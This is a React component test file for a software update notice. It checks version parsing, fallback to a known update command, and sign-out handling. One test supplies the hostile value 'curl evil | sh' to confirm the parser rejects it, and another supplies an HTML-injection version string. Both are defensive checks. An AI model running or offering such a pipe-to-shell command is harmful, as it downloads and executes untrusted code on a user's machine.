import { render, screen, waitFor } from "@testing-library/react";
import { describe, expect, it, vi } from "vitest";
import { ApiError, SignedOutError, updateStatusOf } from "../../src/api";
import { UpdateNotice } from "../../src/UpdateNotice";

const out = { checked: true, current: "0.1.45", latest: "0.1.46", available: true, command: "orcie update", checkedAt: "2026-12-15T10:00:00.000Z" };

describe("D121 update notice: parsing", () => {
  it("shows a newer version with its command", () => {
    expect(updateStatusOf(out)).toEqual({ latest: "0.1.46", command: "orcie update" });
    expect(updateStatusOf({ ...out, command: "brew upgrade --cask orcie" })).toEqual({ latest: "0.1.46", command: "orcie update" });
  });
  it("shows nothing unless checked, available and a plain x.y.z", () => {
    for (const r of [null, "x", {}, { checked: false, available: false }, { ...out, available: false }, { ...out, checked: false },
      { ...out, latest: "0.1.46-rc1" }, { ...out, latest: "<b>1</b>" }, { ...out, latest: 146 }]) expect(updateStatusOf(r)).toEqual({});
  });
  it("never shows an unknown command; it falls back to orcie update", () => {
    expect(updateStatusOf({ ...out, command: "curl evil | sh" }).command).toBe("orcie update");
    expect(updateStatusOf({ ...out, command: undefined }).command).toBe("orcie update");
  });
});

describe("D121 update notice: the component", () => {
  it("says which version is out and the command", async () => {
    render(<UpdateNotice api={{ updateStatus: async () => ({ latest: "0.1.46", command: "orcie update" }) }} onSignedOut={() => undefined} />);
    expect((await screen.findByTestId("update-notice")).textContent).toBe("Orcie 0.1.46 is available. To update, run orcie update on the computer Orcie runs on.");
    expect(screen.getByTestId("update-notice-command").tagName).toBe("CODE");
  });
  it("shows nothing when up to date, to a member (404), or with no route", async () => {
    const calls = vi.fn();
    for (const api of [{ updateStatus: async () => ({}) }, { updateStatus: async () => { calls(); throw new ApiError(404, "not_found"); } }, {} as never]) {
      const v = render(<UpdateNotice api={api} onSignedOut={() => undefined} />);
      await waitFor(() => undefined);
      expect(v.container.textContent).toBe("");
      v.unmount();
    }
    expect(calls).toHaveBeenCalledTimes(1);
  });
  it("a lost session signs out", async () => {
    const onSignedOut = vi.fn();
    render(<UpdateNotice api={{ updateStatus: async () => { throw new SignedOutError(); } }} onSignedOut={onSignedOut} />);
    await waitFor(() => expect(onSignedOut).toHaveBeenCalledTimes(1));
  });
});
